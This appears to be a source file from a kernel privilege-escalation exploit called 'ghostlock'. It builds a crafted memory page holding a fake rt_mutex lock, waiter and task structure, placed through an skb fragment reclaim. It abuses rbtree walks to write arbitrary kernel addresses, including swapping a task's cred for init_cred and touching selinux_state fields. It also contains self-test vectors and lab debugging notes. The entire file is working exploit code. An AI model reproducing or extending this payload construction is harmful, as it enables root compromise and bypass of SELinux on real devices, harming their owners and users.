#include "memory/payload_builder.h"

#include <cstring>

#include <algorithm>
#include <array>
#include <cstddef>
#include <iterator>
#include <span>

#include "kernel/target.h"

using namespace ghostlock;

namespace {
    void store64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    void store32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    uint64_t load64(const unsigned char *p, size_t off) {
        uint64_t value;
        memcpy(&value, p + off, sizeof(value));
        return value;
    }

    /* Design L alias craft page (data/alias-delivery-plan.md §2.3): the
     * reclaim frag copy places buffer[0xE80 + i] at page[i] (PAYLOAD_SEND_LEN
     * arithmetic in kernel/constants.hpp), so a craft element living at
     * buffer_offset in the skb buffer lands at buffer_offset - 0xE80 inside
     * the page image. Pinned element placement (plan §2.3): LOCK@0x000,
     * FOPS@0x100, CRED@0x200, W0@0x300, RIGHT@0x3C0, LEFT@0x3E0,
     * FAKE_TASK@0x400 - the whole craft fits in one 4KB page. */
    constexpr size_t kSkbFragCopyBias = 0xE80;

    constexpr size_t alias_page_offset(size_t buffer_offset) {
        return buffer_offset - kSkbFragCopyBias;
    }

    static_assert(alias_page_offset(kernel::LOCK_OFF) == 0x000);
    static_assert(alias_page_offset(kernel::FOPS_OFF) == 0x100);
    static_assert(alias_page_offset(kernel::CRED_COPY_OFF) == 0x200);
    static_assert(alias_page_offset(kernel::W0_OFF) == 0x300);
    static_assert(alias_page_offset(kernel::RIGHT_OFF) == 0x3C0);
    static_assert(alias_page_offset(kernel::LEFT_OFF) == 0x3E0);
    static_assert(alias_page_offset(kernel::FAKE_TASK_OFF) == 0x400);

    static_assert(alias_page_offset(kernel::LOCK_OFF) == memory::kAliasLockPageOff);
    static_assert(alias_page_offset(kernel::FOPS_OFF) == memory::kAliasFopsPageOff);
    static_assert(alias_page_offset(kernel::CRED_COPY_OFF) == memory::kAliasCredPageOff);
    static_assert(alias_page_offset(kernel::W0_OFF) == memory::kAliasW0PageOff);
    static_assert(alias_page_offset(kernel::RIGHT_OFF) == memory::kAliasRightPageOff);
    static_assert(alias_page_offset(kernel::LEFT_OFF) == memory::kAliasLeftPageOff);
    static_assert(alias_page_offset(kernel::FAKE_TASK_OFF) == memory::kAliasFakeTaskPageOff);

    bool span_store64(std::span<std::byte> bytes, size_t offset,
                      uint64_t value) noexcept {
        if (offset > bytes.size() || sizeof(value) > bytes.size() - offset) {
            return false;
        }
        memcpy(bytes.data() + offset, &value, sizeof(value));
        return true;
    }
} // namespace

namespace ghostlock::memory {
    bool encode_compact_waiter(std::span<std::byte> waiter,
                               const WriteRequest &request,
                               const PayloadWriteLayout &layout) noexcept {
        if (waiter.size() < kCompactWaiterBytes) return false;
        if (layout.right) {
            return span_store64(waiter, 0x18, layout.right) &&
                   span_store64(waiter, 0x20, 0) &&
                   span_store64(waiter, 0x28, request.target);
        }
        return span_store64(waiter, 0x18, layout.parent) &&
               span_store64(waiter, 0x20, layout.right) &&
               span_store64(waiter, 0x28, layout.left);
    }

    bool encode_multicast_waiter(std::span<std::byte> buffer,
                                 size_t waiter_offset, size_t task_offset, size_t lock_offset,
                                 uintptr_t fake_task, uintptr_t fake_lock) noexcept {
        return span_store64(buffer, waiter_offset + task_offset, fake_task) &&
               span_store64(buffer, waiter_offset + lock_offset, fake_lock);
    }

    PayloadWriteLayout payload_write_layout(
        const WriteRequest *request, uintptr_t page_base,
        uintptr_t default_fops, uintptr_t credential_fops,
        uintptr_t init_cred_alias) {
        PayloadWriteLayout layout = {
            .fops = default_fops,
        };
        if (!request || request->mode == WriteMode::Disabled) return layout;

        if (request->preserve_child) {
            layout.right = request->mode == WriteMode::Credential
                               ? init_cred_alias
                               : page_base + 0x100;
        }
        if (request->mode == WriteMode::Credential) {
            layout.fops = credential_fops;
            layout.needs_credential_copy = true;
        }
        layout.parent = request->target - 8;
        return layout;
    }

    void build_compact_waiter_payload(
        unsigned char *waiter, const WriteRequest *request,
        const PayloadWriteLayout *layout) {
        if (!waiter || !request || !layout) return;
        (void) encode_compact_waiter(
            {
                reinterpret_cast<std::byte *>(waiter),
                kCompactWaiterBytes
            },
            *request, *layout);
    }

    int32_t payload_write_layout_matches_request(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!request || !layout || request->mode == WriteMode::Disabled) return 0;
        return request->preserve_child ? layout->right != 0 : layout->right == 0;
    }

    int32_t payload_write_layout_accepts_page(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!payload_write_layout_matches_request(request, layout)) return 0;
        /* W1 stores its page-derived value across selinux_state fields. An even
     * byte 2 clears `initialized` and breaks every subsequent SID lookup. */
        if (request->mode == WriteMode::Zero && request->preserve_child &&
            ((layout->right >> 16) & 1) == 0)
            return 0;
        return 1;
    }

    void build_multicast_waiter_payload(
        unsigned char *buffer, size_t waiter_offset, size_t task_offset,
        size_t lock_offset, uintptr_t fake_task, uintptr_t fake_lock) {
        if (!buffer) return;
        const size_t required = waiter_offset +
                                std::max(task_offset, lock_offset) + sizeof(uint64_t);
        (void) encode_multicast_waiter(
            {reinterpret_cast<std::byte *>(buffer), required}, waiter_offset,
            task_offset, lock_offset, fake_task, fake_lock);
    }

    int32_t build_alias_craft_page(
        unsigned char *page, size_t page_size, const WriteRequest &request,
        const AliasCraftInputs &inputs, PayloadWriteLayout *layout_out) {
        if (!page || !layout_out) return 0;

        const size_t lock_page = alias_page_offset(kernel::LOCK_OFF);
        const size_t cred_page = alias_page_offset(kernel::CRED_COPY_OFF);
        const size_t w0_page = alias_page_offset(kernel::W0_OFF);
        const size_t right_page = alias_page_offset(kernel::RIGHT_OFF);
        const size_t left_page = alias_page_offset(kernel::LEFT_OFF);
        const size_t fake_task_page = alias_page_offset(kernel::FAKE_TASK_OFF);

        /* The planted task fields come from the profile; reject any geometry
         * that would run past the one-page image instead of scribbling. */
        const uint64_t fake_task_end =
                static_cast<uint64_t>(fake_task_page) +
                std::max<uint64_t>({
                    static_cast<uint64_t>(inputs.ft_prio_off) + sizeof(uint32_t),
                    static_cast<uint64_t>(inputs.ft_nprio_off) + sizeof(uint32_t),
                    static_cast<uint64_t>(inputs.ft_tg_off) + sizeof(uint64_t),
                    static_cast<uint64_t>(inputs.ft_pi_lock_off) + sizeof(uint32_t),
                    static_cast<uint64_t>(inputs.ft_pi_wait_off) + 2 * sizeof(uint64_t),
                    static_cast<uint64_t>(inputs.ft_pi_top_off) + sizeof(uint64_t),
                    static_cast<uint64_t>(inputs.ft_pi_blocked_off) + sizeof(uint64_t),
                });
        if (fake_task_end > page_size ||
            static_cast<uint64_t>(left_page) + 3 * sizeof(uint64_t) > page_size) {
            return 0;
        }

        const PayloadWriteLayout layout = payload_write_layout(
            &request, inputs.craft_alias,
            inputs.craft_alias + alias_page_offset(kernel::FOPS_OFF),
            inputs.craft_alias + cred_page,
            inputs.init_cred_alias);
        /* W2 image-VA (replan 2026-12-28, data/w2-image-va-plan.md): in
         * Credential mode the walk stores layout.right (inputs.init_cred_alias)
         * into task->cred. With profile w2_cred_raw this is the runtime
         * image-VA of the real init_cred (valid kernel pointer), so no fake
         * cred copy is required; the CRED slot stays zero and fops only needs
         * to be non-null for the route prepare check. Reject only when no cred
         * value was supplied at all. */
        if (layout.needs_credential_copy && inputs.init_cred_alias == 0) {
            return 0;
        }

        unsigned char *p = page;
        memset(p, 0, page_size);

        const uintptr_t fake_lock = inputs.craft_alias + lock_page;
        const uintptr_t fake_w0 = inputs.craft_alias + w0_page;
        const uintptr_t fake_task = inputs.craft_alias + fake_task_page;

        store32(p, lock_page + 0x00, 0);
        store64(p, lock_page + 0x08, fake_w0);
        store64(p, lock_page + 0x10, fake_w0);
        store64(p, lock_page + 0x18, fake_task | 1);

        if (inputs.compact) {
            /* Design M (iovstack): tree_entry.pc = 1 (root NEGRO, parent NULL).
             * Convención rbtree: RB_RED=0, RB_BLACK=1 (bit0 del pc). La
             * v18.15/b2-M escribía 2 creyéndolo negro — 2 es RAÍZ ROJA y el
             * insert-fixup de ____rb_insert (lib/rbtree.c) sube con
             * gparent = pc crudo = 2 → deref 0x12: root cause de los bites
             * #18/#19 (lab v18.18d §2). Con pc=1 el guard rb_is_black(parent)
             * corta el fixup y el walk completa hasta el STORE LANDED de [11].
             * El erase-relink legacy no cambia: root_swap depende de
             * parent==0 (pc & ~3 == 0), no del bit de color. */
            store64(p, w0_page + 0x00, 1); /* tree_entry.rb_parent_color (RB_BLACK) */
            store64(p, w0_page + 0x08, 0); /* tree_entry.rb_right */
            store64(p, w0_page + 0x10, 0); /* tree_entry.rb_left */
            (void) encode_compact_waiter(
                {reinterpret_cast<std::byte *>(p + w0_page),
                 memory::kCompactWaiterBytes},
                request, layout);
            store64(p, w0_page + 0x30, inputs.waiter_task); /* task */
            store64(p, w0_page + 0x38, fake_lock); /* lock */
            if (inputs.legacy_waiter_layout) {
                store32(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_PRIO_OFF_419),
                        inputs.fake_waiter_prio);
                store64(p, w0_page + 0x48, 0); /* deadline */
            } else {
                store32(p, w0_page + 0x40, 0); /* wake_state */
                store32(p, w0_page + 0x44, inputs.fake_waiter_prio); /* prio */
                store64(p, w0_page + 0x48, 0); /* deadline */
                store64(p, w0_page + 0x50, 0); /* ww_ctx */
            }
        } else {
            store64(p, w0_page + 0x00, 1);
            store64(p, w0_page + 0x08, 0);
            store64(p, w0_page + 0x10, 0);
            store32(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_TREE_PRIO_OFF),
                    inputs.fake_waiter_prio);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_TREE_DEADLINE_OFF), 0);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF) + 0x00,
                    layout.parent);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF) + 0x08,
                    layout.right);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF) + 0x10,
                    layout.left);
            store32(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_PI_TREE_PRIO_OFF),
                    inputs.fake_waiter_prio);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_PI_TREE_DEADLINE_OFF), 0);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_TASK_OFF),
                    inputs.waiter_task);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_LOCK_OFF), fake_lock);
            store32(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_WAKE_STATE_OFF), 0);
            store64(p, w0_page + static_cast<size_t>(kernel::FAKE_WAITER_WW_CTX_OFF), 0);
        }

        store32(p, fake_task_page + (inputs.legacy_waiter_layout
                                         ? static_cast<size_t>(kernel::FAKE_TASK_USAGE_OFF_419)
                                         : static_cast<size_t>(kernel::FAKE_TASK_USAGE_OFF)),
                0x100);
        store32(p, fake_task_page + inputs.ft_prio_off, inputs.fake_task_prio);
        store32(p, fake_task_page + inputs.ft_nprio_off, inputs.fake_task_prio);
        store32(p, fake_task_page + inputs.ft_pi_lock_off, 0);
        store64(p, fake_task_page + inputs.ft_pi_wait_off, 0);
        store64(p, fake_task_page + inputs.ft_pi_wait_off + 0x08, 0);
        store64(p, fake_task_page + inputs.ft_tg_off, inputs.task_group);
        store64(p, fake_task_page + inputs.ft_pi_top_off, inputs.pi_top_task);
        store64(p, fake_task_page + inputs.ft_pi_blocked_off, 0);

        store64(p, right_page + 0x00, layout.parent);
        store64(p, right_page + 0x08, 0);
        store64(p, right_page + 0x10, 0);

        store64(p, left_page + 0x00, layout.parent);
        store64(p, left_page + 0x08, 0);
        store64(p, left_page + 0x10, 0);

        *layout_out = layout;
        return 1;
    }

    int32_t payload_builder_fixed_vector_test(void) {
        static const struct {
            uintptr_t target;
            WriteMode mode;
            int32_t leaf;
            uintptr_t expected_pc;
            uintptr_t expected_left;
        } vectors[] = {
            {
                0xffffff8000123000ULL, WriteMode::Zero, 1,
                0xffffff8000122ff8ULL, 0
            },
            {
                0xffffff8000124000ULL, WriteMode::Zero, 0,
                0xffffff8800210100ULL, 0xffffff8000124000ULL
            },
            {
                0xffffff8000125000ULL, WriteMode::Credential, 0,
                0xffffff802abfd588ULL, 0xffffff8000125000ULL
            },
        };
        const uintptr_t page = 0xffffff8800210000ULL;
        const uintptr_t init_cred = 0xffffff802abfd588ULL;
        for (size_t i = 0; i < std::size(vectors); ++i) {
            std::array<unsigned char, kCompactWaiterBytes> current{};
            const WriteRequest request = WriteRequest::make(
                vectors[i].target, vectors[i].mode, vectors[i].leaf != 0);
            PayloadWriteLayout layout = payload_write_layout(
                &request, page, 0x1111, 0x2222, init_cred);
            build_compact_waiter_payload(current.data(), &request, &layout);
            if (load64(current.data(), 0x18) != vectors[i].expected_pc ||
                load64(current.data(), 0x20) != 0 ||
                load64(current.data(), 0x28) != vectors[i].expected_left ||
                !payload_write_layout_matches_request(&request, &layout) ||
                !payload_write_layout_accepts_page(&request, &layout))
                return 0;
        }
        const WriteRequest w1 = WriteRequest::make(
            0xffffff8000124000ULL, WriteMode::Zero, false);
        PayloadWriteLayout rejected = payload_write_layout(
            &w1, 0xffffff8800200000ULL, 0x1111, 0x2222, init_cred);
        if (payload_write_layout_accepts_page(&w1, &rejected)) return 0;
        rejected.right = 0;
        if (payload_write_layout_matches_request(&w1, &rejected)) return 0;

        std::array < unsigned char, 0x80 > legacy_stamp{};
        std::array < unsigned char, 0x80 > current_stamp{};
        store64(legacy_stamp.data(), 0x20 + 0x28, 0xffffff8800005800ULL);
        store64(legacy_stamp.data(), 0x20 + 0x30, 0xffffff8800001000ULL);
        build_multicast_waiter_payload(
            current_stamp.data(), 0x20, 0x28, 0x30,
            0xffffff8800005800ULL, 0xffffff8800001000ULL);
        if (memcmp(legacy_stamp.data(), current_stamp.data(),
                   legacy_stamp.size()) != 0)
            return 0;
        std::byte undersized[0x2f]{};
        if (encode_compact_waiter(undersized, w1, rejected)) return 0;
        /* Multicast geometry that would run past the supplied span is rejected
     * instead of written out of bounds. */
        std::array<std::byte, 0x40> multicast_small{};
        if (encode_multicast_waiter(
            multicast_small, 0x20, 0x28, 0x30, 0x1111, 0x2222))
            return 0;
        return 1;
    }
} // namespace ghostlock::memory
